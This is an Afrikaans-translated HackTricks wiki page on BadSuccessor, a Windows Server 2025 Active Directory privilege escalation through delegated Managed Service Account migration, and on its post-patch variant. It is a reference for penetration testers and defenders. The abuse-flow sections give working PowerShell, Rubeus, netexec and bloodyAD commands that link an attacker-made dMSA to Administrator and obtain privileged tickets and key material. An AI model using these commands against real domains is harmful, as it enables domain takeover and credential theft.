# BadSuccessor

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

**BadSuccessor** misbruik die migrasiewerkvloei vir **gedelegeerde Managed Service Accounts** (**dMSA**) wat in **Windows Server 2025** bekendgestel is. ’n dMSA kan via **`msDS-ManagedAccountPrecededByLink`** aan ’n verouderde rekening gekoppel word en deur die migrasietoestande beweeg wat in **`msDS-DelegatedMSAState`** gestoor word. As ’n aanvaller ’n dMSA in ’n skryfbare OU kan skep en daardie eienskappe kan beheer, kan die KDC kaartjies vir die aanvallerbeheerde dMSA uitreik met die **magtigingskonteks van die gekoppelde rekening**.<sup>[[2]](#references)</sup>

In die praktyk beteken dit dat ’n gebruiker met lae voorregte wat slegs gedelegeerde OU-regte het, ’n nuwe dMSA kan skep, dit aan `Administrator` kan koppel, die migrasietoestand kan voltooi en dan ’n TGT kan verkry waarvan die PAC bevoorregte groepe soos **Domain Admins** bevat.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="dmsa-migration-details-that-matter"></span>Belangrike besonderhede oor dMSA-migrasie

- dMSA is ’n **Windows Server 2025** -funksie.
- `Start-ADServiceAccountMigration` stel die migrasie in die **beginde** toestand.
- `Complete-ADServiceAccountMigration` stel die migrasie in die **voltooide** toestand.
- `msDS-DelegatedMSAState = 1` beteken dat die migrasie begin het.
- `msDS-DelegatedMSAState = 2` beteken dat die migrasie voltooi is.
- Tydens ’n wettige migrasie is die dMSA bedoel om die rekening wat vervang word, deursigtig te vervang. Daarom behou die KDC/LSA toegang wat die vorige rekening reeds gehad het.<sup>[[3]](#references)</sup>

Microsoft Learn meld ook dat die oorspronklike rekening tydens migrasie aan die dMSA gekoppel word, en dat die dMSA bedoel is om toegang te verkry tot dit waartoe die ou rekening toegang gehad het.<sup>[[3]](#references)</sup> Dit is die sekuriteitsaanname wat BadSuccessor misbruik.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements"></span>Vereistes

1. ’n Domein waar **dMSA bestaan**, wat beteken dat **Windows Server 2025** -ondersteuning aan die AD-kant beskikbaar is.
2. Die aanvaller kan **`msDS-DelegatedManagedServiceAccount`-voorwerpe** in ’n OU skep, of het daar ekwivalente, ruim regte om kinderobjekte te skep.
3. Die aanvaller kan die relevante dMSA-kenmerke **skryf** of die dMSA wat hulle pas geskep het, ten volle beheer.
4. Die aanvaller kan Kerberos-kaartjies aanvra vanuit ’n domeinverbinde konteks of deur ’n tonnel wat LDAP/Kerberos bereik.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="practical-checks"></span>Praktiese kontroles

Die duidelikste aanduiding vir ’n operateur is om die domein-/bosvlak te verifieer en te bevestig dat die omgewing reeds die nuwe Server 2025-stapel gebruik:

```powershell
Get-ADDomain | Select Name,DomainMode
Get-ADForest | Select Name,ForestMode
```

As jy waardes soos `Windows2025Domain` en `Windows2025Forest` sien, behandel **BadSuccessor-/dMSA-migrasiemisbruik** as ’n prioriteitskontrole.

Jy kan ook skryfbare OU’s opspoor waar dMSA-skepping gedelegeer is, met behulp van openbare nutsgoed:<sup>[[1]](#references)</sup>

```powershell
.\Get-BadSuccessorOUPermissions.ps1
```

```bash
netexec ldap <dc> -u <user> -p '<pass>' -M badsuccessor
```

## <span class="translation-source-anchor" id="abuse-flow"></span>Misbruikvloei

1. Skep ’n dMSA in ’n OU waar jy gedelegeerde regte het om kindvoorwerpe te skep.
2. Stel **`msDS-ManagedAccountPrecededByLink`** in op die DN van ’n bevoorregte teiken, soos `CN=Administrator,CN=Users,DC=corp,DC=local`.
3. Stel **`msDS-DelegatedMSAState`** in op `2` om aan te dui dat die migrasie voltooi is.
4. Versoek ’n TGT vir die nuwe dMSA en gebruik die terugontvange kaartjie om toegang tot bevoorregte dienste te verkry.<sup>[[2]](#references)</sup>

PowerShell-voorbeeld:<sup>[[2]](#references)</sup>

```powershell
New-ADServiceAccount -Name attacker_dMSA -DNSHostName host.corp.local -Path "OU=Delegated,DC=corp,DC=local"
Set-ADServiceAccount attacker_dMSA -Add @{
    msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=corp,DC=local"
}
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Voorbeelde van kaartjieversoeke / operasionele nutsmiddels:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
Rubeus.exe asktgs /targetuser:attacker_dMSA$ /service:krbtgt/corp.local /dmsa /opsec /nowrap /ptt /ticket:<machine_tgt>
netexec ldap <dc> -u <user> -p '<pass>' -M badsuccessor -o TARGET_OU='OU=Delegated,DC=corp,DC=local' DMSA_NAME=attacker TARGET_ACCOUNT=Administrator
```

## <span class="translation-source-anchor" id="why-this-is-more-than-privilege-escalation"></span>Waarom dit meer as ’n eskalasie van voorregte is

Tydens ’n wettige migrasie moet Windows ook hê dat die nuwe dMSA kaartjies kan hanteer wat vir die vorige rekening uitgereik is voordat daar oorgeskakel word. Daarom kan dMSA-verwante kaartjiemateriaal **huidige** en **vorige** sleutels in die **`KERB-DMSA-KEY-PACKAGE`** -vloei bevat.<sup>[[2]](#references)</sup>

In ’n aanvallerbeheerde vals migrasie kan dié gedrag BadSuccessor verander in:<sup>[[2]](#references)</sup>

- **Eskalasie van voorregte** deur bevoorregte groep-SID’s in die PAC te erf.
- **Blootstelling van geloofsbrongmateriaal** omdat die hantering van vorige sleutels materiaal kan blootlê wat gelykstaande is aan die voorganger se RC4/NT-hash in kwesbare werkvloeie.

Dit maak die tegniek nuttig vir sowel direkte domeinoorname as opvolgaksies soos pass-the-hash of breër kompromittering van geloofsbronne.

## <span class="translation-source-anchor" id="bettersuccessor-after-the-kdc-patch"></span>BetterSuccessor ná die KDC-regstelling

Die reggestelde KDC valideer albei kante van ’n dMSA-migrasie. Behalwe die dMSA se `msDS-ManagedAccountPrecededByLink` en migrasietoestand, moet die voorganger terugwys na die dMSA deur middel van `msDS-SupersededManagedAccountLink` en ’n versoenbare `msDS-SupersededServiceAccountState` hê. ’n Eenrigtingskakel misluk nou; ’n rekening wat slegs ’n dMSA kan skep, kan nie enige willekeurige voorganger benoem nie. Met `CreateChild`-regte vir ’n dMSA in ’n OU **en** effektiewe skryftoegang tot die migrasie-eienskappe van die gekose teikenrekening, kan ’n aanvaller die wederkerige skakel instel. Die gevolglike dMSA-kaartjie kan die voorganger se magtigingskonteks bevat en sy sleutels in die dMSA-sleutelpakket blootlê. Dit is ’n geteikende pad vir toegang tot geloofsbronne en voorregversterking, nie ’n bewys dat die oorspronklike BadSuccessor met ’n willekeurige teiken steeds op reggestelde DC’s uitgebuit kan word nie.<sup>[[5]](#references)[[6]](#references)</sup>

In ’n laboratorium waar skryftoegang tot die teikenrekening bevestig is, kan `bloodyAD` die dMSA skep en die gepaarde migrasieskryfbewerkings uitvoer. Versoek die dMSA-kaartjie met behulp van die terugontvange Kerberos-materiaal en kontroleer die teikenrekening se werklike toestemmings voordat jy aanneem dat sy voorregte of hash herwin is. Die naam van die nutsmiddel se `badSuccessor`-subopdrag beteken nie dat die ongepatchte eenrigtinggedrag van toepassing is nie.<sup>[[7]](#references)</sup>

```bash
KRB5CCNAME=operator.ccache bloodyAD -d example.local --host dc.example.local -k add badSuccessor test_dmsa --ou 'OU=DMSAHolder,DC=example,DC=local' -t 'CN=Target User,OU=Users,DC=example,DC=local'
```

## <span class="translation-source-anchor" id="notes-on-patch-status"></span>Aantekeninge oor regstellings se status

Die oorspronklike BadSuccessor-gedrag is **nie bloot ’n teoretiese kwessie van ’n voorskouweergawe uit 2025 nie**. Microsoft het dit **CVE-2025-53779** toegeken en ’n sekuriteitsopdatering in **Augustus 2025** gepubliseer.<sup>[[4]](#references)</sup> Hou hierdie aanval gedokumenteer vir:

- **laboratoriums / CTF’s / aanvals-oefeninge**
- **ongepatchte Windows Server 2025-omgewings**
- **validering van OU-delegerings en dMSA-blootstelling tydens assesserings**

Moenie aanneem dat ’n Windows Server 2025-domein kwesbaar is net omdat dMSA bestaan nie; verifieer die pleistervlak en toets versigtig.

## <span class="translation-source-anchor" id="tools"></span>Gereedskap

- [Akamai BadSuccessor-nutsgoed](https://github.com/akamai/BadSuccessor)
- [SharpSuccessor](https://github.com/logangoins/SharpSuccessor)
- [NetExec `badsuccessor`-module](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [HTB: Eighteen - BadSuccessor dMSA-misbruik tot Domeinadministrateur (0xdf)](https://0xdf.gitlab.io/2026/04/11/htb-eighteen.html)
- [2] [Akamai - BadSuccessor: Misbruik van dMSA om voorregte in Active Directory te eskaleer](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [3] [Microsoft Learn - Oorsig van gedelegeerde bestuurde diensrekeninge](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/delegated-managed-service-accounts/delegated-managed-service-accounts-overview)
- [4] [Microsoft-sekuriteitsreaksiesentrum - CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)
- [5] [Akamai - BadSuccessor is dood, lank lewe BadSuccessor(?)](https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch)
- [6] [Altered Security - BetterSuccessor: Misbruik steeds dMSA ná die pleister](https://www.alteredsecurity.com/post/bettersuccessor-still-abusing-dmsa-for-privilege-escalation-badsuccessor-after-patch)
- [7] [0xdf - HTB: Kontrolepunt](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../../banners/hacktricks-training.md}}
